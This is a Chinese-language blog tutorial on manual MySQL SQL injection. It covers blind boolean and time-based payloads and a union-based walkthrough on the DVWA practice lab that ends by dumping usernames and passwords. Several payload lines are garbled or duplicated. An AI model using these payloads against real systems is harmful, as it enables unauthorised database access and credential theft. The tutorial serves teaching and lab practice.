---
title: 手工sql注入
date: 2026-12-02 01:17:00
categories:
  - Web安全
tags:
  - sql注入
description: sql注入相关操作
---

### mysql中常用的系统表

| **数据库** | **表名** | **描述** |  |
| --- | --- | --- | --- |
| information_schema | tables | mysql中存储的全部表名，使用table_schema指定数据库名 | select table_schema.tables where table_scheama=数据库名 |
| information_schema | columns | mysql中存储全部其他表的字段名，使用table_name指定表名 | select information_schema.columns where table_name=表名 |

> Information_schema是mysql中自带的一个数据库，这个数据库中包含了其他数据的各种信息，包括数据库中的表名、权限、字段名等。

### 增删改查

对数据库进行操作的四个功能点都可能存在sql注入，如：

- 查询：select \* from news where id=$id
- 增加：insert into news (字段名) values (数据)
- 删除：delete from news where id=$id
- 修改：update news set id=$id

黑盒测试看不到源码，只能看到页面和接口。所以第一步是猜：

- 搜索框/详情页 → 大概率 `SELECT`
- 注册、留言、上传 → 大概率 `INSERT`
- 修改昵称、改密码 → 大概率 `UPDATE`
- 删除按钮、批量删除 → 大概率 `DELETE`

除此之外部分业务应用功能也可能存在sql注入，如以下头部：

- UA(User-Agent):

场景1：对UA设备指定显示方案

场景2：对UA设备进行信息记录

- XFF(X-Forwarded-For):

场景1：限制IP访问功能

场景2：记录IP访问日志

- Cookie:

场景：开发人员在编写一个根据用户 ID（存储在Cookie中）来查询信息的功能

- Referer:

场景：网站期望登录请求来自于本站页面，如果Referer是其他来源，则拒绝登录。

### 盲注

接下来就是sql注入的方式：

如果说数据有回显，那么普通注入即可。

如果说数据不回显，那么需要采用盲注的方式：

- 布尔盲注（页面正常/异常）

and length(database())=7;

and left(database(),1)='p';

and left(database(),2)='pi';

and substr(database(),1,1)='p';

and substr(database(),2,1)='i';

and ord(left(database(),1))=112;

- 延时盲注（无条件）

and sleep(1);

and if(1>2,sleep(1),0);

and if(1<2,sleep(1),0);

还有一个报错注入，属于一半盲注的范畴，正确情况数据并不回显，只能靠错误信息带出数据。前提需要语句有报错处理。

[Mysql报错注入示例](https://www.cnblogs.com/impulse-/p/14227189.html)

[12种报错注入+万能语句](https://www.jianshu.com/p/bc35f8dd4f7c)

部分语法解释：

| 语法 | 解释 |
| --- | --- |
| like 'ro%' | 判断字符串是否以ro开头 |
| like 'roo\_' | 判断 |
| ~~regexp '^xiaodi[a-z]'~~ | ~~匹配xiaodi开头的。挺鸡肋的，用like就行~~ |
| if(条件,5,0) | 条件成立 返回5 反之 返回0 |
| sleep(5) | SQL语句延时执行5秒 |
| mid(a,b,c) | 从位置b开始，截取a字符串的c位 |
| substr(a,b,c) | 从位置b开始，截取字符串a的c长度 |
| left(database(),1) | left(a,b)从左侧截取a的前b位 |
| length(database())=8 | 判断数据库database()名的长度 |
| ord=ascii ascii(x)=97 | 判断x的ascii码是否等于97 |

### 经典手工注入流程

参考文章：[https://anchorety.github.io/2020/01/18/sql注入——手工注入/](https://anchorety.github.io/2020/01/18/sql注入——手工注入/)

#### 1.注入点测试

​ 注入点测试主要分为**是否存在sql注入检测**与**sql注入类型检测**两个部分。**要检测时候否存在sql注入**只需要在要进行检测的参数后面加单引号，看是会因单引号个数不匹配而报错（这里的报错不一定是真的报错，可能只是页面不再正常显示之前的内容也可以看做报错的一种）。

> http://xxx/abc.php?id=1'

​ sql注入的注入点的类型主要分为数字型注入点和字符型注入点两种，分别对应着要进行sql注入的参数值在数据库中存储的类型是字符型还是数字型，直接影响到后面进行后续的注入的一些细节。

##### 数字型检测

​ 当输入变量的类型为数字类型时，可以使用and 1=1和and 1=2配合进行注入点类型进行检测:

> Url 地址中输入 `http://xxx/abc.php?id= x and 1=1` 页面依旧运行正常，继续进行下一步。Url 地址中继续输入 `http://xxx/abc.php?id= x and 1=2` 页面运行错误，则说明此 Sql 注入为数字型注入。

原因为:

> 如果当前注入点类型为数字型，​ 当输入 `and 1=1`时，后台执行 Sql 语句：`select * from <表名> where id = x and 1=1`,没有语法错误且逻辑判断为正确，所以返回正常。​ 当输入 `and 1=2`时，后台执行 Sql 语句：`select * from <表名> where id = x and 1=2`,没有语法错误但是逻辑判断为假，所以返回错误。而如果该注入点类型为字符型，​ 当输入`and 1=1`和 `and 1=2`时，后台执行sql语句：`select * from <表名> where id='x and 1=1'`和 `select * from <表名> where id='x and 1=1`,将and语句作为字符进行id匹配，应该都没有查询结果，与事实不符因此该注入点为数字型注入点。

##### 字符型注入点检测

当输入变量为字符型时，可以使用’’ and ‘1’=’1和 ‘ and ‘1’=’2配合进行注入点类型检测：

> 1.Url 地址中输入 `http://xxx/abc.php?id= x' and '1'='1` 页面依旧运行正常，继续进行下一步。2.Url 地址中继续输入 `http://xxx/abc.php?id= x' and '1'='2'` 页面运行错误，则说明此 Sql 注入为数字型注入。

原因与上面的数字型注入点检测原理类似，这里就不进行详细讲述了，感兴趣的读者可以自己尝试解释一下。

#### 2.当前表行数测试

​ 这里之所以要进行数据表行数测试是因为后面使用union进行联合查询时，明确后面要进行合并查询的列数。

要进行列数测试要使用order by进行测试，不断增加后面的数字，直到出错为止。

> http://xxx/abc.php?id=x order by 8

下面为使用dvwa进行注入测试时的行数测试为例，当使用oder by 1和2时，页面正常显示

![](/images/%E5%88%97%E6%95%B0%E6%B5%8B%E8%AF%95.png)

当将数字升到3是，产生如下报错，因此我们可以知道该表中只有两行。

![](https://github.com/AnchoretY/images/blob/master/blog/%E5%88%97%E6%95%B0%E6%B5%8B%E8%AF%952.png?raw=true)

#### 3.测试当前表中那些列有回显

 `# and 1=2为了不展示本改进心跳查询的内容，只展示union进行联合查询的内容#`
 `最后的#是为了闭合本来sql语句中后面的‘http://xxx/abc.php?id=x and 1=2 union select 1,2#\n`

这里dvwa表中本身就只有两列数据全部在前台进行显示

![](https://github.com/AnchoretY/images/blob/master/blog/%E5%B1%95%E7%A4%BA%E5%88%97%E6%B5%8B%E8%AF%95.png?raw=true)

#### 4.查询数据库名称

​ 查询当前数据库名称我们可以直接使用数据库内置函数database()进行获取，利用该函数进行当前数据库名称获取的典型注入代码如下所示:

`# 这里将database函数卸载第二个参数位置处，将在第二个参数展示的位置进行展示。也可以写在第一个参数位置http://xxx/abc.php?id=x and 1=2 union select 1,database()#t 1,database()#`

​ 这里获取到了mysql中存在着名为dvwa的数据库

![](https://github.com/AnchoretY/images/blob/master/blog/%E6%89%8B%E5%B7%A5%E6%B3%A8%E5%85%A5-%E6%95%B0%E6%8D%AE%E5%BA%93%E5%90%8D%E7%A7%B0%E8%8E%B7%E5%8F%96.png?raw=true)

#### 5.数据表名获取

​ 表名获取利用系统自带数据中（mysql中的information_schema）中的tables表中的内容进行获取。tables表中常用的字段如下表所示：

| **数据表** | **字段** | **含义** |
| --- | --- | --- |
| tables | table_schema | 字段所属的数据库名 |
| tables | table_name | 字段所属的表名 |

​ 使用下面的语句进行表名探索：

 `plain\nhttp://xxx/abc.php?id=x and 1=2 union select 1,table_name from information_schema.tables where table_schema='dvwa'#`

![](https://github.com/AnchoretY/images/blob/master/blog/%E6%89%8B%E5%B7%A5%E6%B3%A8%E5%85%A5-%E8%A1%A8%E5%90%8D%E8%8E%B7%E5%8F%96.png?raw=true)

#### 6.字段获取

​ 字段获取利用系统自带的数据库（mysql中的information_schema）中的columns表中内容进行获取。columns表中常用字段如下表所示：

| **数据表** | **字段** | **含义** |
| --- | --- | --- |
| columns | table_schema | 字段所属的数据库名 |
| columns | table_name | 字段所属的表名 |
| columns | column_name | 字段名称 |

​ 使用下面语完成对指定表中的字段名称进行探索：

 `plain\nhttp://xxx/abc.php?id=x and 1=2 union select 1,column_name from information_schema.columns where table_schema='dvwa' and table_name='users'#schema='dvwa' and table_name='users'#`

![](https://github.com/AnchoretY/images/blob/master/blog/%E6%89%8B%E5%B7%A5%E6%B3%A8%E5%85%A5-%E8%A1%A8%E4%B8%AD%E5%88%97%E5%90%8D%E8%8E%B7%E5%8F%96.png?raw=true)

​ 从上面的例子中我们可以看到在users表中存在着User和Password两个字段保存着网站管理员的用户和密码，接下来就可以直接对这两列的内容进行获取了。

#### 7.读取关键字段

 `plain\nhttp://xxx/abc.php?id=x and 1=2 union select user,password from dvwa.users #`

![](/images/%E6%89%8B%E5%B7%A5%E6%B3%A8%E5%85%A5%E2%80%94%E2%80%94%E7%94%A8%E6%88%B7%E5%90%8D%E5%AF%86%E7%A0%81%E8%8E%B7%E5%8F%96.png)
